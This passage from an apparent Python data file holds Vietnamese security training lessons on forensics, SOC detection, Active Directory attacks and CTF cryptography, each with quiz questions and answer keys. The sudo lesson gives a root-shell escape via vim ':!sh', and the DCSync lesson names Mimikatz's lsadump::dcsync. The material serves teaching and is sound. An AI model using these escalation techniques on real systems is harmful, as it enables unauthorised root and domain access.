     "Bằng chứng số chỉ có giá trị khi bạn chứng minh được nó chưa bị sửa. Vì vậy đừng cắm thẳng ổ cứng nghi vấn vào máy mình: chỉ cần cắm vào, Windows đã có thể tự ghi thêm lên ổ. "
     "Người ta gắn ổ qua một thiết bị gọi là write blocker, nó cho đọc nhưng chặn mọi lệnh ghi.\n\n"
     "Tiếp theo là tạo bản sao từng bit rồi tính hash, thường là SHA-256, cho cả bản gốc lẫn bản sao. Hai giá trị khớp nhau thì bản sao đúng nguyên vẹn. Mọi phân tích "
     "về sau đều làm trên bản sao.\n\n"
     "Cuối cùng là ghi lại chuỗi hành trình bằng chứng: ai cầm, lúc nào, để làm gì, giao cho ai. Thiếu một mắt xích là có cớ để người ta bác bỏ nó.",
     [("Thiết bị nào cho đọc ổ cứng nhưng chặn mọi lệnh ghi?", ["write blocker", "writeblocker"],
       "Write blocker có loại phần cứng và phần mềm. Loại phần cứng thường được tin cậy hơn vì không phụ thuộc hệ điều hành."),
      ("Hàm hash nào thường dùng để chứng minh bản sao còn nguyên vẹn?", ["SHA-256", "SHA256"],
       "MD5 và SHA-1 đã bị tạo được va chạm nên không nên dùng một mình. SHA-256 là lựa chọn phổ biến hiện nay.")]),

    ("malware", "Mã độc trốn trong tiến trình tử tế",
     "Chạy một file lạ thì dễ bị chú ý, nên mã độc thích chui vào một tiến trình có sẵn như `explorer.exe`. Cách cổ điển: xin một vùng nhớ trong tiến trình kia, "
     "chép mã vào, rồi tạo một luồng để chạy đoạn mã đó. Sysmon ghi việc tạo luồng trong tiến trình khác ở Event ID 8.\n\n"
     "Một biến thể khác là process hollowing. Mã độc khởi động một chương trình hợp lệ ở trạng thái tạm dừng, khoét bỏ ruột bên trong, thay bằng mã của nó rồi cho chạy tiếp. "
     "Nhìn trong Task Manager vẫn là cái tên quen thuộc.\n\n"
     "Vì tên không đáng tin, hãy nhìn hành vi: `svchost.exe` không phải con của `services.exe`, hay `notepad.exe` tự dưng nối ra một máy chủ lạ, đều đáng mở ra xem.",
     [("Sysmon ghi việc tạo luồng trong tiến trình khác ở Event ID nào?", ["8"],
       "Event ID 8 là CreateRemoteThread. Vài phần mềm hợp lệ cũng làm vậy, nên cần nhìn cặp nguồn và đích."),
      ("Kỹ thuật khoét ruột một tiến trình hợp lệ rồi thay mã gọi là gì?", ["process hollowing", "hollowing"],
       "Hollowing để lại dấu: nội dung trong bộ nhớ không khớp với file trên ổ đĩa. Sysmon có Event ID 25 để bắt kiểu can thiệp này.")]),

    ("ctf", "RSA trong CTF: tìm chỗ người ta làm ẩu",
     "RSA dựa trên việc nhân hai số nguyên tố lớn thì dễ, còn tách ngược lại thì rất khó. Khoá công khai gồm n, tích của hai số đó, và e. Hầu như ở đâu bạn cũng thấy "
     "e bằng 65537.\n\n"
     "Đề CTF không bắt bạn phá RSA thật, mà giấu một chỗ làm ẩu. Nếu n nhỏ, tra thử trên trang factordb xem đã có ai tách chưa. Nếu e bằng 3 và thông điệp ngắn, không được đệm, "
     "lấy căn bậc ba của bản mã có khi ra luôn. Nếu có hai khoá khác nhau, thử tính gcd, tức ước chung lớn nhất, của hai số n: máy sinh số ngẫu nhiên kém có thể dùng lại "
     "một số nguyên tố, và khi đó cả hai khoá cùng vỡ.\n\n"
     "Chuyện dùng lại số nguyên tố này từng xảy ra ngoài đời: năm 2012 các nhà nghiên cứu quét Internet và tính ra khoá riêng của hàng chục nghìn máy theo đúng cách đó.",
     [("Giá trị e phổ biến nhất trong khoá RSA là bao nhiêu?", ["65537"],
       "65537 là số nguyên tố và chỉ có hai bit 1, nên tính nhanh mà tránh được các lỗi hay gặp khi e bằng 3."),
      ("Có hai số n nghi dùng chung một số nguyên tố, tính gì để tìm ra nó?", ["gcd", "ước chung lớn nhất", "UCLN"],
       "gcd của hai n chính là số nguyên tố dùng chung. Tính gcd rất nhanh, kể cả với số vài nghìn bit.")]),

    ("linux", "sudo -l: câu đầu tiên nên hỏi",
     "Có được một tài khoản thường trên máy Linux, việc đầu tiên nên thử là gõ `sudo -l`. Lệnh này liệt kê những gì tài khoản đó được phép chạy với quyền của người khác, thường là root. "
     "Dòng nào có chữ NOPASSWD nghĩa là chạy được mà không hỏi mật khẩu.\n\n"
     "Nghe vô hại, nhưng nhiều chương trình có cách mở ra một shell từ bên trong. Được phép chạy `vim` bằng sudo tức là có root, vì trong vim gõ `:!sh` là ra shell. "
     "`less`, `find`, `awk` hay `tar` cũng vậy. Trang GTFOBins liệt kê sẵn cách làm cho từng chương trình.\n\n"
     "Nếu bạn là người quản trị: chỉ cấp đúng lệnh cần dùng, ghi đường dẫn đầy đủ, tránh dấu * trong luật, và đừng cấp quyền cho chương trình nào có thể mở shell.",
     [("Lệnh nào liệt kê những gì bạn được chạy bằng sudo?", ["sudo -l", "sudo --list"],
       "sudo -l có mặt trong mọi danh sách kiểm tra leo quyền trên Linux, vì nhanh và hay trúng."),
      ("Từ khoá nào trong luật sudo cho chạy mà không hỏi mật khẩu?", ["NOPASSWD"],
       "NOPASSWD tiện cho việc tự động hoá, nhưng ai chiếm được tài khoản đó thì có luôn quyền kèm theo.")]),

    ("crypto", "Hash thôi chưa đủ, phải có khoá",
     "Gửi kèm hash để người nhận biết dữ liệu không bị sửa, nghe hợp lý, nhưng kẻ đứng giữa sửa dữ liệu rồi tính lại hash là xong. Muốn chặn thì hash phải trộn với một khoá bí mật "
     "mà chỉ hai bên biết. Cách làm chuẩn tên là HMAC.\n\n"
     "Đừng tự chế bằng cách nối khoá vào trước dữ liệu rồi lấy SHA-256. Với những hàm như SHA-256, biết hash và độ dài đầu vào là tính tiếp được hash của dữ liệu nối thêm phía sau, "
     "không cần biết khoá. Kiểu tấn công đó gọi là length extension.\n\n"
     "HMAC tránh được vì nó hash hai lần, lần sau bọc lấy lần trước. Bạn gặp HMAC mỗi ngày: chữ ký HS256 trong JWT, chữ ký webhook của GitHub, và mã sáu số trong "
     "ứng dụng xác thực đều dùng nó.",
     [("Cách chuẩn để trộn khoá bí mật vào hash tên là gì?", ["HMAC"],
       "HMAC cho người nhận biết hai điều cùng lúc: dữ liệu chưa bị sửa, và người gửi có khoá."),
      ("Kiểu tấn công nối thêm dữ liệu mà không cần biết khoá gọi là gì?", ["length extension", "length extension attack"],
       "SHA-256 và MD5 dính lỗi này khi dùng kiểu nối khoá vào trước. SHA-3 và HMAC thì không.")]),

    # 50 bài SOC, DFIR, pentest, malware: Claude Duet soạn, đã soát lại ngày 22/12/2026
    ("soc", "Golden Ticket: vé giả ký bằng khoá thật",
     "Trong Active Directory, mọi vé TGT đều được bảo vệ bằng khoá của một tài khoản đặc biệt tên là `krbtgt`. Ai lấy được hash của krbtgt, thường là sau khi đã chiếm một domain controller, có thể tự in vé TGT cho bất kỳ ai, với bất kỳ quyền nào. Kỹ thuật này gọi là Golden Ticket, mã ATT&CK T1558.001.\n\n"
     "Vé giả hay lộ ở chi tiết nhỏ: thời hạn vé khác hẳn chính sách của miền, kiểu mã hoá RC4 trong một miền vốn chỉ dùng AES, hoặc có yêu cầu vé dịch vụ mà không thấy yêu cầu TGT nào đi trước.\n\n"
     "Cách thu hồi là đổi mật khẩu krbtgt hai lần. Tài khoản này nhớ hai mật khẩu gần nhất, nên đổi một lần thì mật khẩu cũ vẫn còn dùng được. Microsoft khuyên chờ ít nhất 10 giờ giữa hai lần đổi, bằng thời hạn vé mặc định.",
     [("Hash của tài khoản nào cho phép tự in Golden Ticket?", ["krbtgt"],
       "krbtgt là tài khoản mà KDC dùng để bảo vệ mọi TGT. Lộ hash của nó tức là lộ chìa khoá của cả miền."),
      ("Phải đổi mật khẩu krbtgt mấy lần để vô hiệu vé giả?", ["hai lần", "hai", "2", "2 lần"],
       "Lịch sử mật khẩu của krbtgt giữ 2 bản gần nhất. Đổi lần thứ hai mới đẩy được mật khẩu bị lộ ra khỏi lịch sử.")]),

    ("soc", "DCSync: giả làm domain controller để xin mật khẩu",
     "Các domain controller đồng bộ dữ liệu với nhau qua giao thức Directory Replication Service Remote Protocol, viết tắt MS-DRSR (giao diện RPC của nó hay được gọi là DRSUAPI). Dữ liệu đồng bộ gồm cả hash mật khẩu.\n\n"
     "DCSync, mã ATT&CK T1003.006, lợi dụng đúng điều đó: từ một máy bình thường, kẻ tấn công gọi API sao chép như thể mình là một domain controller, rồi xin hash của bất kỳ tài khoản nào, kể cả krbtgt. Công cụ quen thuộc nhất cho việc này là Mimikatz. Muốn làm được phải có quyền sao chép như Replicating Directory Changes, mặc định thuộc Administrators, Domain Admins, Enterprise Admins và tài khoản máy của domain controller.\n\n"
     "Dấu hiệu cần săn: một yêu cầu sao chép thư mục xuất phát từ máy không phải domain controller. Đồng thời rà danh sách ai đang có quyền sao chép.",
     [("Giao thức sao chép giữa các domain controller viết tắt là gì?", ["MS-DRSR", "DRSR", "DRSUAPI"],
       "MS-DRSR là giao thức sao chép chính thức. Yêu cầu sao chép đến từ máy trạm thay vì domain controller là cảnh báo đỏ."),
      ("Công cụ nào nổi tiếng nhất với kỹ thuật DCSync?", ["Mimikatz"],
       "Mimikatz có lệnh lsadump::dcsync. ATT&CK ghi nhận kỹ thuật này thường được chạy từ máy không phải domain controller bằng Mimikatz hoặc công cụ tương tự.")]),

    ("soc", "Defender đã thấy mã độc, nhưng đã xử lý chưa?",
     "Microsoft Defender Antivirus ghi các sự kiện phát hiện vào log riêng của nó. Hai mã SOC cần thuộc: Event ID 1116 nghĩa là đã phát hiện mã độc hoặc phần mềm không mong muốn, Event ID 1117 nghĩa là Defender đã thực hiện hành động để bảo vệ máy.\n\n"
     "Cả hai đều có các trường như tên mối đe doạ, mức độ, đường dẫn file, người dùng và tiến trình liên quan. Riêng 1117 có thêm trường Action, cho biết Defender đã làm gì.\n\n"
     "Đừng thấy 1117 là yên tâm. Nếu chính sách đặt hành động mặc định là không làm gì, Defender vẫn sinh 1116, rồi một 1117 với Action là Allow, nghĩa là đã phát hiện nhưng không xử lý. Một 1116 không có 1117 đi kèm cũng đáng mở ra xem.",
     [("Event ID nào của Defender báo vừa phát hiện mã độc?", ["1116"],
       "1116 là MALWAREPROTECTION_STATE_MALWARE_DETECTED. Nó chỉ nói đã thấy, chưa nói đã xử lý."),
      ("Event ID nào của Defender báo đã thực hiện hành động bảo vệ?", ["1117"],
       "1117 là MALWAREPROTECTION_STATE_MALWARE_ACTION_TAKEN. Hãy đọc trường Action: Allow nghĩa là mối đe doạ vẫn còn đó.")]),

    ("soc", "Ai vừa được thêm vào nhóm quản trị?",
     "Sau khi chiếm được một tài khoản, kẻ tấn công thường tự đưa mình vào một nhóm có quyền cao để dùng lâu dài. Windows ghi việc này trong log Security, và mã sự kiện phụ thuộc vào loại nhóm.\n\n"
     "Thêm thành viên vào nhóm security kiểu local, ví dụ nhóm Administrators trên một máy, sinh Event ID 4732. Với nhóm kiểu global của miền là 4728, còn nhóm kiểu universal là 4756. Hai loại sau chỉ có ở nhóm của miền. Các sự kiện này chỉ ghi khi thao tác thành công.\n\n"
     "Cách dùng thực tế: lập danh sách các nhóm nhạy cảm, rồi cảnh báo mỗi khi có 4728, 4732 hay 4756 nhắm vào chúng. Ghép với sự kiện tạo tài khoản ngay trước đó là ra một chuỗi rất đáng ngờ.",
     [("Thêm người vào nhóm local như Administrators sinh Event ID nào?", ["4732"],
       "4732 là 'A member was added to a security-enabled local group'. Nó ghi cả tài khoản thực hiện lẫn thành viên được thêm."),
      ("Thêm người vào nhóm security kiểu global của miền sinh Event ID nào?", ["4728"],
       "4728 giống 4732 nhưng cho nhóm global, còn 4756 cho nhóm universal. Nên đặt cảnh báo cho cả ba.")]),

    ("soc", "Luật hộp thư: cửa sau của lừa đảo email doanh nghiệp",
     "Khi chiếm được hộp thư Microsoft 365 của ai đó, kẻ tấn công hay tạo một luật hộp thư để chuyển tiếp thư ra ngoài, hoặc tự động dời thư sang một thư mục ít ai mở. Nạn nhân không thấy thư trả lời của đối tác, còn kẻ tấn công thì đọc được hết.\n\n"
     "Nhật ký kiểm toán ghi lại ba thao tác: `New-InboxRule` là tạo luật mới, `Set-InboxRule` là sửa luật, `Remove-InboxRule` là xoá luật. Để tìm ai đã làm, dùng lệnh `Search-UnifiedAuditLog` lọc theo ba thao tác này trong khoảng thời gian nghi vấn.\n\n"
     "Để xem luật đang tồn tại, `Get-InboxRule` liệt kê từng luật kèm hành động chuyển, xoá hay chuyển tiếp. Một luật tên vô nghĩa, chuyển thư có chữ 'invoice' vào thư mục lạ, là dấu hiệu kinh điển.",
     [("Thao tác nào trong nhật ký kiểm toán ghi việc tạo luật hộp thư mới?", ["New-InboxRule"],
       "New-InboxRule ngay sau một lần đăng nhập lạ là tổ hợp đáng xem ngay. Set-InboxRule thì cho biết luật cũ bị sửa."),
      ("Lệnh PowerShell nào tìm kiếm trong nhật ký kiểm toán hợp nhất?", ["Search-UnifiedAuditLog"],
       "Search-UnifiedAuditLog lọc được theo người dùng, khoảng ngày và tên thao tác, nên trả lời nhanh câu hỏi ai đã tạo luật.")]),

    ("soc", "MFA fatigue: dội thông báo cho tới khi người dùng bấm đồng ý",
     "Mật khẩu đã lộ nhưng còn vướng MFA? Kẻ tấn công cứ đăng nhập liên tục, khiến điện thoại nạn nhân nhận hết thông báo này tới thông báo khác. Chỉ cần một lần người dùng bấm đồng ý cho xong chuyện là cửa mở. ATT&CK gọi kỹ thuật này là Multi-Factor Authentication Request Generation, mã T1621.\n\n"
     "Cách chặn tốt nhất là bỏ kiểu bấm một nút. Với number matching, màn hình đăng nhập hiện một con số và người dùng phải gõ đúng số đó vào ứng dụng xác thực. Ai không tự đăng nhập thì không có số để gõ. Microsoft Authenticator đã bật number matching cho mọi thông báo đẩy.\n\n"
     "Phía SOC nên cảnh báo khi một tài khoản nhận nhiều yêu cầu MFA bị từ chối trong thời gian ngắn, và dạy người dùng báo lại mọi thông báo mà họ không tự gây ra.",
     [("Mã ATT&CK của kỹ thuật dội yêu cầu MFA là gì?", ["T1621"],
       "T1621 nằm trong tactic Credential Access. Nhiều yêu cầu MFA bị từ chối liên tiếp rồi một lần chấp nhận là mẫu cần săn."),
      ("Cơ chế bắt người dùng gõ số hiện trên màn hình đăng nhập gọi là gì?", ["number matching", "khớp số"],
       "Number matching buộc người duyệt phải nhìn thấy màn hình đăng nhập, nên dội thông báo không còn tác dụng.")]),

    ("soc", "Kim tự tháp nỗi đau: chặn cái gì thì kẻ tấn công đau nhất",
     "Năm 2013, David Bianco đưa ra Pyramid of Pain để xếp các loại dấu hiệu theo mức độ khó chịu cho kẻ tấn công khi bị bạn phát hiện. Từ dưới lên: giá trị hash, địa chỉ IP, tên miền, dấu vết trên mạng và trên máy, công cụ, và trên đỉnh là TTPs.\n\n"
     "Ở đáy, hash rất dễ đổi: sửa một byte là có hash mới, nên chặn hash chỉ làm kẻ tấn công mất vài giây. Đổi IP hay tên miền cũng không tốn bao nhiêu. Càng lên cao càng khó: phải tìm công cụ mới, rồi phải học cách làm mới.\n\n"
     "TTPs (tactics, techniques, procedures) là thói quen hành vi. Bắt được hành vi, ví dụ cách kẻ tấn công lấy mật khẩu từ bộ nhớ, thì đổi file hay đổi máy chủ cũng không thoát. Đó là lý do luật phát hiện theo hành vi đáng đầu tư hơn danh sách IOC.",
     [("Bậc dưới cùng, dễ đổi nhất của kim tự tháp là gì?", ["hash", "hash values", "giá trị hash", "hash value"],
       "Hash đổi chỉ bằng một byte. Vẫn nên dùng hash để chặn nhanh, nhưng đừng coi đó là phòng thủ lâu dài."),
      ("Đỉnh kim tự tháp, khó đổi nhất, là gì?", ["TTPs", "TTP"],
       "Ép kẻ tấn công học hành vi mới là điều tốn thời gian nhất với họ, nên phát hiện theo TTPs bền nhất.")]),

    ("soc", "Cyber Kill Chain: bảy bước của một cuộc xâm nhập",
     "Cyber Kill Chain do các nhà nghiên cứu của Lockheed Martin là Hutchins, Cloppert và Amin mô tả. Nó chia một cuộc xâm nhập thành bảy giai đoạn: Reconnaissance (do thám), Weaponization (chế vũ khí), Delivery (phát tán), Exploitation (khai thác), Installation (cài đặt), Command and Control (điều khiển) và Actions on Objectives (hành động theo mục tiêu).\n\n"
     "Weaponization là lúc kẻ tấn công ghép mã khai thác với cửa hậu thành một gói có thể gửi đi, ví dụ một file tài liệu độc. Bước này diễn ra phía họ nên bạn không thấy, nhưng dấu vết của nó lại nằm trong file bạn nhận được.\n\n"
     "Ý chính của mô hình: kẻ tấn công phải đi trọn chuỗi, còn người phòng thủ chỉ cần cắt đứt một mắt xích. Chặn ở giai đoạn càng sớm thì thiệt hại càng ít.",
     [("Cyber Kill Chain có bao nhiêu giai đoạn?", ["bảy", "7"],
       "Bảy giai đoạn từ do thám tới hành động theo mục tiêu. ATT&CK chi tiết hơn nhiều, nhưng Kill Chain vẫn hữu ích để nói chuyện với lãnh đạo."),
      ("Giai đoạn ghép mã khai thác với cửa hậu thành gói gửi đi gọi là gì?", ["Weaponization", "chế vũ khí"],
       "Weaponization nằm giữa Reconnaissance và Delivery. Phân tích file độc giúp suy ngược ra công cụ kẻ tấn công đã dùng ở bước này.")]),

    ("soc", "TLP 2.0: nhãn màu cho tin tình báo được phép đi xa tới đâu",
     "Khi chia sẻ thông tin về mối đe doạ, người gửi gắn nhãn Traffic Light Protocol (TLP) để người nhận biết được kể lại cho ai. FIRST công bố TLP 2.0 vào tháng 8 năm 2022.\n\n"
     "Các nhãn: TLP:RED chỉ cho đúng những người nhận. TLP:AMBER cho chia sẻ trong tổ chức và khách hàng của mình khi cần biết. TLP:AMBER+STRICT, nhãn mới của bản 2.0, chỉ cho chia sẻ trong nội bộ tổ chức nhận. TLP:GREEN cho lan trong cộng đồng nhưng không đăng công khai. TLP:CLEAR thì không giới hạn.\n\n"
     "TLP:CLEAR thay cho TLP:WHITE của bản cũ. Nếu bạn còn thấy WHITE trong báo cáo, đó là tài liệu theo chuẩn trước 2.0.",
     [("Nhãn nào trong TLP 2.0 thay cho TLP:WHITE?", ["TLP:CLEAR", "CLEAR"],
       "CLEAR nghĩa là phát tán không giới hạn, chỉ còn tuân theo bản quyền thông thường."),
      ("Nhãn nào chỉ cho chia sẻ trong nội bộ tổ chức nhận?", ["TLP:AMBER+STRICT", "AMBER+STRICT"],
       "AMBER+STRICT chặt hơn AMBER thường, vốn còn cho chia sẻ với khách hàng của tổ chức.")]),

    ("soc", "STIX và TAXII: ngôn ngữ và đường ống của tình báo mối đe doạ",
     "Khi các tổ chức trao đổi tin tình báo mối đe doạ, họ cần một cách viết chung để máy đọc được, và một cách chuyển chung. OASIS chuẩn hoá cả hai.\n\n"
     "STIX (Structured Threat Information Expression) là ngôn ngữ và định dạng tuần tự hoá để mô tả tình báo: chỉ báo, nhóm tấn công, mã độc, chiến dịch và quan hệ giữa chúng. TAXII (Trusted Automated Exchange of Intelligence Information) là giao thức tầng ứng dụng để chuyển dữ liệu đó, chạy trên HTTPS.\n\n"
     "Nhớ gọn: STIX là nội dung, TAXII là đường vận chuyển. Một nền tảng tình báo nhận gói STIX qua TAXII từ nhà cung cấp, rồi đẩy chỉ báo sang SIEM để đối chiếu với log của bạn.",
     [("Ngôn ngữ chuẩn để mô tả tin tình báo mối đe doạ viết tắt là gì?", ["STIX"],
       "STIX mô tả cả đối tượng lẫn quan hệ, ví dụ mã độc nào được nhóm nào dùng trong chiến dịch nào."),
      ("Giao thức chuyển dữ liệu tình báo chạy trên HTTPS viết tắt là gì?", ["TAXII"],
       "TAXII là giao thức tầng ứng dụng. Dữ liệu chở trên TAXII thường là STIX.")]),

    ("soc", "Giải phẫu một luật Suricata",
     "Suricata là hệ thống phát hiện xâm nhập mạng. Mỗi luật gồm ba phần: action quyết định làm gì khi khớp, ví dụ `alert`; header nêu giao thức, địa chỉ, cổng và chiều đi; còn options nằm trong ngoặc đơn, chứa chi tiết của luật.\n\n"
     "Ví dụ phần header `http $HOME_NET any -> $EXTERNAL_NET any` nghĩa là lưu lượng HTTP đi từ mạng nội bộ ra ngoài. Trong phần options, `msg` là dòng mô tả hiện trong cảnh báo, `content` là chuỗi cần tìm trong dữ liệu, `sid` là số định danh riêng của luật, lớn hơn 0, còn `rev` là phiên bản của luật.\n\n"
     "Mỗi lần sửa luật thì tăng `rev`, giữ nguyên `sid`. Nhờ vậy cảnh báo cũ và mới vẫn gom được về cùng một luật khi thống kê.",
     [("Từ khoá nào cho mỗi luật một số định danh riêng?", ["sid"],
       "sid phải là số lớn hơn 0 và không trùng. Nó là khoá để tra luật từ một cảnh báo."),
      ("Từ khoá nào thể hiện phiên bản của luật, tăng lên mỗi lần sửa?", ["rev"],
       "rev đi cùng sid: sid nói luật nào, rev nói bản sửa thứ mấy.")]),

    ("soc", "Splunk: mấy trường mặc định cần thuộc",
     "Mỗi sự kiện đưa vào Splunk đều được gắn sẵn một số trường mặc định, và hầu hết truy vấn bắt đầu bằng chúng. `index` là tên kho chứa sự kiện, nếu không chỉ định thì vào `main`. `host` là máy hoặc thiết bị sinh ra sự kiện. `source` là file hoặc luồng dữ liệu gốc, ví dụ đường dẫn một file log.\n\n"
     "`sourcetype` cho biết định dạng dữ liệu, ví dụ `access_combined` cho log web. Splunk dựa vào nó để tách sự kiện và trích trường, nên khai sai sourcetype là truy vấn sau này ra kết quả lệch.\n\n"
     "Còn `_time` chứa thời điểm của sự kiện dưới dạng UNIX time, và là trục của mọi dòng thời gian. Khi điều tra, thu hẹp theo index, sourcetype và khoảng thời gian trước tiên vừa nhanh vừa đỡ bỏ sót.",
     [("Trường mặc định nào chứa thời điểm sự kiện?", ["_time"],
       "_time lưu dưới dạng UNIX time. Giờ hiển thị trên giao diện là đã đổi sang múi giờ của người xem."),
      ("Trường mặc định nào cho biết định dạng của dữ liệu đầu vào?", ["sourcetype"],
       "sourcetype quyết định cách Splunk tách và hiểu sự kiện, nên nó gần như luôn có mặt trong truy vấn tốt.")]),

    ("soc", "Zeek: mỗi kết nối một dòng",
     "Zeek là công cụ giám sát mạng, nó không chặn gì mà ghi lại lưu lượng thành nhiều file log theo giao thức. File quan trọng nhất là `conn.log`: mỗi dòng là một kết nối TCP hoặc UDP, cho biết ai nói chuyện với ai, lúc nào, bao lâu, qua giao thức gì.\n\n"
     "Mỗi kết nối được Zeek gán một mã định danh duy nhất tên là `uid`. Các log khác về cùng kết nối đó, như log HTTP hay DNS, cũng mang uid này. Thấy một kết nối lạ trong conn.log, lấy uid của nó tìm sang các log khác là ra toàn bộ câu chuyện.\n\n"
     "Conn.log rất hợp để săn beaconing: lọc các kết nối tới cùng một đích với khoảng cách gần đều nhau, kích thước gần giống nhau, kéo dài nhiều giờ.",
     [("File log nào của Zeek ghi mỗi kết nối TCP và UDP?", ["conn.log", "conn"],
       "conn.log là bản tóm tắt tầng 3 và tầng 4 của mọi kết nối, nơi bắt đầu của hầu hết cuộc điều tra mạng bằng Zeek."),
      ("Trường nào là mã định danh dùng để nối một kết nối với các log khác?", ["uid"],
       "uid do Zeek gán cho từng kết nối. Cùng uid trong nhiều log nghĩa là cùng một kết nối.")]),

    ("dfir", "Registry nằm ở đâu trên ổ đĩa",
     "Registry trông như một cây duy nhất, nhưng trên ổ đĩa nó được chia thành nhiều file gọi là hive. Phần lớn hive của hệ thống nằm trong `%SystemRoot%\\System32\\Config`: file `SAM` chứa tài khoản cục bộ, `SECURITY` chứa chính sách bảo mật, `SOFTWARE` chứa phần mềm đã cài, `SYSTEM` chứa cấu hình hệ thống và dịch vụ.\n\n"
     "Mỗi người dùng có hive riêng là `NTUSER.DAT` trong thư mục hồ sơ của họ. Khi người đó đăng nhập, hive được nạp vào dưới HKEY_USERS và hiện ra thành HKEY_CURRENT_USER.\n\n"
     "Với điều tra số, đừng chỉ chép file chính. Các file đi kèm như `.LOG` chứa thay đổi chưa kịp ghi vào hive. Thiếu chúng, bạn có thể bỏ lỡ đúng những thao tác cuối cùng trước khi máy bị thu giữ.",
     [("Hive registry riêng của từng người dùng là file nào?", ["NTUSER.DAT", "ntuser"],
       "NTUSER.DAT chứa dấu vết hoạt động của người dùng như UserAssist, danh sách file mở gần đây và một phần ShellBags."),
      ("Hive nào chứa tài khoản người dùng cục bộ?", ["SAM"],
       "SAM lưu tài khoản cục bộ và hash mật khẩu của chúng, nên nó luôn nằm trong danh sách file cần thu.")]),

    ("dfir", "ShimCache và AmCache: chương trình này đã từng có mặt",
     "ShimCache, tên kỹ thuật là AppCompatCache, nằm trong hive SYSTEM tại khoá `Session Manager\\AppCompatCache`. Windows ghi vào đó thông tin các file thực thi để phục vụ tương thích ứng dụng. Cẩn thận: có mặt trong ShimCache chưa chắc là đã chạy, vì file chỉ cần tồn tại trên máy cũng có thể được ghi.\n\n"
     "AmCache là một file hive riêng, `C:\\Windows\\AppCompat\\Programs\\Amcache.hve`. Nó lưu đường dẫn và hash SHA-1 của file thực thi và DLL. Có SHA-1 nghĩa là bạn tra được file đó trên VirusTotal ngay cả khi kẻ tấn công đã xoá nó.\n\n"
     "Cả hai nguồn đều nên được kiểm chéo với Prefetch và log sự kiện trước khi kết luận một chương trình đã chạy lúc nào.",
     [("AppCompatCache (ShimCache) nằm trong hive nào?", ["SYSTEM"],
       "Khoá nằm dưới HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager. Nó cho biết file từng có mặt, không tự chứng minh việc thực thi."),
      ("AmCache lưu hash loại gì của file thực thi?", ["SHA-1", "SHA1"],
       "SHA-1 trong Amcache.hve giúp tra file đã bị xoá. Kết hợp với đường dẫn, bạn biết công cụ nào từng nằm ở đâu.")]),

    ("dfir", "UserAssist: Explorer đếm số lần bạn mở chương trình",
     "Windows Explorer ghi lại các chương trình người dùng mở qua giao diện vào khoá `HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist`, tức nằm trong NTUSER.DAT của từng người.\n\n"
     "Điểm lạ là tên các mục không ở dạng đọc được: chúng được mã hoá bằng ROT13, tức dịch mỗi chữ cái đi 13 vị trí. Ví dụ `pzq.rkr` giải ra là `cmd.exe`. Đây chỉ là làm rối, không phải bảo mật, công cụ nào cũng giải được.\n\n"
     "Dữ liệu của mỗi mục gồm số lần chạy và thời điểm chạy gần nhất. Vì gắn với từng hồ sơ người dùng, UserAssist trả lời được câu hỏi mà Prefetch không trả lời: chính người nào đã mở chương trình đó.",
     [("Tên các mục trong UserAssist được làm rối bằng cách nào?", ["ROT13", "rot 13"],
       "ROT13 dịch mỗi chữ cái đi 13 vị trí, làm hai lần là về như cũ. CyberChef giải được trong một bước."),
      ("Ngoài thời điểm chạy gần nhất, UserAssist còn lưu gì?", ["số lần chạy", "run count", "số lần"],
       "Số lần chạy cho biết công cụ được dùng một lần hay thường xuyên, hữu ích khi dựng lại hành vi của người dùng.")]),

    ("dfir", "ShellBags: thư mục đã xoá vẫn để lại dấu",
     "Khi bạn mở một thư mục trong Explorer, Windows nhớ cách hiển thị của nó: kiểu xem, kích thước biểu tượng, vị trí cửa sổ. Những thiết lập này gọi là ShellBags, lưu trong registry của từng người dùng.\n\n"
     "Từ Windows 7 trở đi, ShellBags nằm ở hai hive: NTUSER.DAT (khoá `Software\\Microsoft\\Windows\\Shell\\BagMRU` và `Bags`) và `UsrClass.dat` trong `AppData\\Local\\Microsoft\\Windows` của người dùng. Đường dẫn này không đổi trên Windows 8, 10 và 11.\n\n"
     "Giá trị điều tra lớn nhất: ShellBags có thể còn ghi một thư mục đã bị xoá, hoặc nằm trên USB hay ổ mạng đã rút. Nếu người dùng nói chưa từng mở thư mục `Luong_2024` trên ổ USB, ShellBags có thể nói khác. Dù vậy, công cụ dọn dẹp có thể xoá chúng.",
     [("Thiết lập hiển thị thư mục lưu trong registry gọi là gì?", ["ShellBags", "ShellBag"],
       "ShellBags chứng minh người dùng đã duyệt tới một thư mục, kể cả thư mục trên thiết bị đã rút."),
      ("Ngoài NTUSER.DAT, hive nào của người dùng chứa ShellBags?", ["UsrClass.dat", "UsrClass"],
       "UsrClass.dat nằm trong AppData\\Local\\Microsoft\\Windows. Thu hồ sơ người dùng mà quên file này là thiếu một nửa ShellBags.")]),

    ("dfir", "Jump Lists: danh sách gần đây của từng ứng dụng",
     "Bấm chuột phải vào một ứng dụng trên thanh tác vụ, bạn thấy danh sách file mở gần đây của nó. Đó là Jump Lists, và chúng nằm trong thư mục `AppData\\Roaming\\Microsoft\\Windows\\Recent\\AutomaticDestinations` của người dùng, mỗi ứng dụng một file đuôi `.automaticDestinations-ms`.\n\n"
     "Mỗi file là một OLE Compound File chứa nhiều luồng. Các luồng đánh số theo hệ hex có cấu trúc giống file shortcut LNK, nên đọc được bằng công cụ phân tích LNK. Luồng `DestList` đóng vai danh sách gần đây, cho biết mục nào được mở gần nhất.\n\n"
     "Thư mục bên cạnh, `CustomDestinations`, chứa các file `.customDestinations-ms` do ứng dụng tự quản. Công cụ như JLECmd của Eric Zimmerman đọc được cả hai loại.",
     [("File Jump List tự động có đuôi là gì?", [".automaticDestinations-ms", "automaticDestinations-ms"],
       "Mỗi ứng dụng có một file riêng, tên file là mã định danh của ứng dụng đó."),
      ("Luồng nào trong Jump List đóng vai danh sách mục mở gần đây?", ["DestList"],
       "DestList cho thứ tự và thời điểm truy cập, còn các luồng đánh số chứa dữ liệu kiểu LNK của từng mục.")]),

    ("dfir", "USN Journal: NTFS ghi sổ mọi thay đổi",
     "Trên mỗi ổ NTFS, hệ thống có thể giữ một change journal gọi là USN Journal (update sequence number). Mỗi khi file hoặc thư mục được tạo, xoá, đổi tên hay sửa, NTFS nối thêm một bản ghi vào cuối journal, ghi loại thay đổi và đối tượng bị đổi.\n\n"
